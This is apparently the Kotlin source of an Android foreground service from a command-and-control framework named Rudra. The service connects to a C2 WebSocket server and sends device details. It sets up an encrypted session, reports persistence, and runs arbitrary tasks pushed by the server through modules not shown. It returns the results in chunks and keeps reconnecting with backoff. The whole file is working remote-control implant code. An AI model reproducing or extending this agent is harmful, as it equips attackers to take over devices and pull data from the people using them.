package com.rudra.agent

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.os.BatteryManager
import android.os.Build
import android.os.IBinder
import android.os.PowerManager
import android.os.SystemClock
import com.rudra.agent.crypto.RudraCrypto
import com.rudra.agent.modules.AgentContext
import com.rudra.agent.modules.Modules
import com.rudra.agent.protocol.Envelope
import com.rudra.agent.protocol.Protocol
import com.rudra.agent.protocol.buildResult
import com.rudra.agent.protocol.makeAck
import com.rudra.agent.protocol.makeEnvelope
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.Response
import okhttp3.WebSocket
import okhttp3.WebSocketListener
import okio.ByteString
import org.json.JSONObject
import java.util.concurrent.Executors
import java.util.concurrent.ScheduledFuture
import java.util.concurrent.TimeUnit
import java.util.concurrent.TimeoutException

/**
 * Foreground service hosting the C2 WebSocket session.
 *
 * Phases: DISCONNECTED -> HANDSHAKE (text hello) -> SESSION (binary AES-GCM frames).
 * Reconnects with exponential backoff 1s -> 30s, matching agent/core.py.
 */
class AgentService : Service() {

    companion object {
        const val ACTION_START = "com.rudra.agent.START"
        const val ACTION_STOP = "com.rudra.agent.STOP"
        const val CHANNEL_ID = "rudra_agent"
        const val NOTIF_ID = 1001
        var statusListener: ((String) -> Unit)? = null
        var windowHolder: android.view.Window? = null
    }

    fun attachWindow(w: android.view.Window) {
        windowHolder = w
        ctx?.window = w
    }

    private enum class Phase { DISCONNECTED, HANDSHAKE, SESSION }

    private var client: OkHttpClient? = null
    private var ws: WebSocket? = null
    @Volatile private var phase = Phase.DISCONNECTED
    private var cipher: RudraCrypto.SessionCipher? = null
    private var chunkSize = Protocol.DEFAULT_CHUNK_SIZE
    private var heartbeatMs = Protocol.DEFAULT_HEARTBEAT_MS
    private var helloNonce: ByteArray = ByteArray(0)
    @Volatile private var backoffS = 1.0
    private var startedAt = 0L
    private var identity: Identity? = null
    private var ctx: AgentContext? = null

    private val taskExecutor = Executors.newCachedThreadPool()
    private val scheduler = Executors.newSingleThreadScheduledExecutor()
    private var heartbeatFuture: ScheduledFuture<*>? = null
    private var reconnectFuture: ScheduledFuture<*>? = null

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        startRealtime = SystemClock.elapsedRealtime()
        createChannel()
        startForeground(NOTIF_ID, buildNotification("starting"))
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        when (intent?.action) {
            ACTION_STOP -> {
                log("stop requested")
                stopSelf()
                return START_NOT_STICKY
            }
            else -> {
                if (identity == null) {
                    identity = Identity.load(this)
                }
                identity?.let {
                    log("service start; identity ${it.label} (${it.agentId})")
                    connect()
                } ?: log("no identity stored yet")
            }
        }
        return START_STICKY
    }

    override fun onDestroy() {
        heartbeatFuture?.cancel(false)
        reconnectFuture?.cancel(false)
        ws?.close(1000, "service stop")
        client?.dispatcher?.executorService?.shutdown()
        taskExecutor.shutdown()
        scheduler.shutdown()
        super.onDestroy()
    }

    // ---------------- connect / handshake ----------------

    private fun connect() {
        val id = identity ?: return
        cancelReconnect()
        // increment boot_count once per service start
        if (startedAt == 0L) startedAt = System.currentTimeMillis()
        val bootCount = id.bootCount + 1
        val fresh = id.copy(bootCount = bootCount)
        identity = fresh
        Identity.save(this, fresh)
        ctx?.let { it.bootCount = bootCount }

        val url = id.c2Url
        val c = OkHttpClient.Builder()
            .pingInterval(20, TimeUnit.SECONDS)
            .readTimeout(0, TimeUnit.MILLISECONDS)
            .build()
        client = c
        log("connecting to $url")
        ws = c.newWebSocket(Request.Builder().url(url).build(), listener)
    }

    private val listener = object : WebSocketListener() {
        override fun onOpen(webSocket: WebSocket, response: Response) {
            phase = Phase.HANDSHAKE
            val id = identity ?: return
            helloNonce = RudraCrypto.randomNonce32()
            val hello = JSONObject()
            hello.put("type", Protocol.HS_HELLO)
            hello.put("agent_key", id.agentKey)
            hello.put("agent_id", id.agentId)
            hello.put("nonce", Protocol.b64e(helloNonce))
            hello.put("version", Protocol.APP_VERSION)
            hello.put("platform", Protocol.PLATFORM)
            hello.put("app_version", Protocol.APP_VERSION)
            val dev = JSONObject()
            dev.put("model", Build.MODEL)
            dev.put("os", Protocol.PLATFORM)
            dev.put("os_version", Build.VERSION.RELEASE)
            hello.put("device", dev)
            webSocket.send(hello.toString())
            log("hello sent (key ${id.agentKey.take(12)}...)")
        }

        override fun onMessage(webSocket: WebSocket, text: String) {
            if (phase != Phase.HANDSHAKE) return
            try {
                val obj = JSONObject(text)
                when (obj.optString("type")) {
                    Protocol.HS_REJECT -> {
                        val reason = obj.optString("reason", "unknown")
                        log("rejected by server: $reason")
                        webSocket.close(1000, reason)
                        scheduleReconnect()
                    }
                    Protocol.HS_WELCOME -> onWelcome(obj)
                }
            } catch (e: Exception) {
                log("bad handshake text: ${e.message}")
            }
        }

        override fun onMessage(webSocket: WebSocket, bytes: ByteString) {
            if (phase != Phase.SESSION) return
            val c = cipher ?: return
            val env = try {
                Envelope.fromJson(c.open(bytes.toByteArray()))
            } catch (e: Exception) {
                log("frame decrypt/parse failed: ${e.message}")
                return
            }
            when (env.type) {
                Protocol.T_TASK -> taskExecutor.execute { runTask(env) }
                Protocol.T_MODULE_LIST ->
                    log("module list received: ${env.payload.optJSONArray("modules")?.length() ?: 0} modules")
                Protocol.T_AGENT_REBOOT -> sendEnv(makeAck(env.id, "ok", "reboot recorded"))
                else -> sendEnv(makeAck(env.id, "error", "agent: unknown type ${env.type}"))
            }
        }

        override fun onClosed(webSocket: WebSocket, code: Int, reason: String) {
            log("closed $code $reason")
            handleDrop()
        }

        override fun onFailure(webSocket: WebSocket, t: Throwable, response: Response?) {
            log("ws failure: ${t.message}")
            handleDrop()
        }
    }

    private fun onWelcome(obj: JSONObject) {
        val id = identity ?: return
        try {
            val serverPub = Protocol.b64d(obj.getString("server_pub"))
            val serverNonce = Protocol.b64d(obj.getString("server_nonce"))
            val salt = helloNonce + serverNonce
            val shared = RudraCrypto.ecdhShared(Protocol.b64d(id.agentPriv), serverPub)
            val key = RudraCrypto.deriveSessionKey(shared, salt)
            cipher = RudraCrypto.SessionCipher(key)
            val cfg = obj.optJSONObject("config")
            chunkSize = cfg?.optInt("chunk_size", Protocol.DEFAULT_CHUNK_SIZE) ?: Protocol.DEFAULT_CHUNK_SIZE
            heartbeatMs = obj.optLong("heartbeat_ms", Protocol.DEFAULT_HEARTBEAT_MS)
            backoffS = 1.0
            phase = Phase.SESSION
            val c = ctx ?: AgentContext(applicationContext, id, startedAt, id.bootCount).also {
                it.window = windowHolder
                ctx = it
            }
            c.window = windowHolder
            c.moduleCount = obj.optJSONArray("modules")?.length() ?: 0
            startHeartbeat()
            log("session established (chunk=$chunkSize hb=${heartbeatMs}ms modules=${c.moduleCount})")
            sendPersist()
            sendModuleListReq()
        } catch (e: Exception) {
            log("welcome handling failed: ${e.message}")
            ws?.close(1000, "welcome_error")
        }
    }

    private fun sendPersist() {
        val id = identity ?: return
        val p = JSONObject()
        p.put("installed", true)
        p.put("state_file", Identity.file(applicationContext).path)
        p.put("boot_count", id.bootCount)
        sendEnv(makeEnvelope(Protocol.T_PERSIST, p))
    }

    private fun sendModuleListReq() {
        sendEnv(makeEnvelope(Protocol.T_MODULE_LIST_REQ, JSONObject()))
    }

    private fun sendEnv(env: Envelope) {
        val c = cipher
        val w = ws
        if (c == null || w == null || phase != Phase.SESSION) return
        w.send(okio.Buffer().write(c.seal(env.toJsonBytes())).readByteString())
    }

    // ---------------- heartbeat ----------------

    private fun startHeartbeat() {
        heartbeatFuture?.cancel(false)
        val periodS = (heartbeatMs / 1000).coerceAtLeast(1L)
        heartbeatFuture = scheduler.scheduleAtFixedRate({
            if (phase != Phase.SESSION) return@scheduleAtFixedRate
            val p = JSONObject()
            p.put("battery", batteryPct())
            p.put("network", networkType())
            p.put("uptime_s", round1((SystemClock.elapsedRealtime() - startRealtime) / 1000.0))
            p.put("tasks_pending", 0)
            p.put("state", "idle")
            ctx?.lastHeartbeatMs = System.currentTimeMillis()
            sendEnv(makeEnvelope(Protocol.T_HEARTBEAT, p))
        }, periodS, periodS, TimeUnit.SECONDS)
    }

    private var startRealtime = 0L

    private fun batteryPct(): Any? {
        return try {
            val sticky = registerReceiver(null, android.content.IntentFilter(Intent.ACTION_BATTERY_CHANGED))
            val level = sticky?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
            val scale = sticky?.getIntExtra(BatteryManager.EXTRA_SCALE, -1) ?: -1
            if (level >= 0 && scale > 0) (100.0 * level / scale).toInt() else JSONObject.NULL
        } catch (e: Exception) {
            JSONObject.NULL
        }
    }

    private fun networkType(): String {
        return try {
            val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
            val caps = cm.activeNetwork?.let { cm.getNetworkCapabilities(it) } ?: return "none"
            when {
                caps.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) -> "wifi"
                caps.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) -> "mobile"
                caps.hasTransport(NetworkCapabilities.TRANSPORT_ETHERNET) -> "ethernet"
                else -> "other"
            }
        } catch (e: Exception) {
            "none"
        }
    }

    private fun round1(v: Double): Double = Math.round(v * 10.0) / 10.0

    // ---------------- task execution ----------------

    private fun runTask(env: Envelope) {
        val c = ctx ?: return
        val pl = env.payload
        val taskId = pl.optString("task_id", "?")
        val module = pl.optString("module", "?")
        val params = pl.optJSONObject("params") ?: JSONObject()
        val ttlMs = pl.optLong("ttl_ms", Protocol.DEFAULT_TTL_MS)
        log("task $taskId module=$module")
        val callable = object : java.util.concurrent.Callable<com.rudra.agent.modules.MResult> {
            override fun call() = Modules.execute(c, module, params)
        }
        val future = taskExecutor.submit(callable)
        val res = try {
            future.get(ttlMs, TimeUnit.MILLISECONDS)
        } catch (e: TimeoutException) {
            future.cancel(true)
            com.rudra.agent.modules.MResult(
                Protocol.S_TIMEOUT, "ttl",
                JSONObject().put("ttl_ms", ttlMs), null)
        } catch (e: Exception) {
            com.rudra.agent.modules.MResult(Protocol.S_ERROR, "crash",
                JSONObject().put("error", e.message ?: ""), null)
        }
        if (res.status == Protocol.S_OK) c.tasksDone++ else c.tasksFailed++
        log("task $taskId -> ${res.status} ${res.code ?: ""}")
        val (resultPayload, chunks) = buildResult(taskId, res.status, res.code, res.meta, res.data, chunkSize)
        sendEnv(makeEnvelope(Protocol.T_TASK_RESULT, resultPayload, env.id))
        val total = chunks.size
        for ((seq, part) in chunks) {
            val cp = JSONObject()
            cp.put("task_id", taskId)
            cp.put("seq", seq)
            cp.put("total", total)
            cp.put("data_b64", Protocol.b64e(part))
            sendEnv(makeEnvelope(Protocol.T_CHUNK, cp, env.id))
        }
    }

    // ---------------- reconnect ----------------

    private fun handleDrop() {
        if (phase == Phase.DISCONNECTED) return
        phase = Phase.DISCONNECTED
        cipher = null
        heartbeatFuture?.cancel(false)
        heartbeatFuture = null
        scheduleReconnect()
    }

    private fun scheduleReconnect() {
        val delay = backoffS
        log("reconnecting in ${delay}s")
        reconnectFuture?.cancel(false)
        reconnectFuture = scheduler.schedule({
            if (phase == Phase.DISCONNECTED) connect()
        }, delay.toLong(), TimeUnit.SECONDS)
        backoffS = (backoffS * 2).coerceAtMost(30.0)
    }

    private fun cancelReconnect() {
        reconnectFuture?.cancel(false)
        reconnectFuture = null
    }

    // ---------------- misc ----------------

    private fun createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            nm.createNotificationChannel(
                NotificationChannel(CHANNEL_ID, "Rudra agent", NotificationManager.IMPORTANCE_LOW))
        }
    }

    private fun buildNotification(text: String): Notification {
        val base = Notification.Builder(this, CHANNEL_ID)
            .setContentTitle("Rudra agent")
            .setContentText(text)
            .setSmallIcon(android.R.drawable.ic_menu_upload)
            .setOngoing(true)
        return base.build()
    }

    private fun log(msg: String) {
        val line = "[rudra] ${msg}"
        android.util.Log.i("RudraAgent", msg)
        statusListener?.let { l -> android.os.Handler(android.os.Looper.getMainLooper()).post { l(line) } }
    }
}
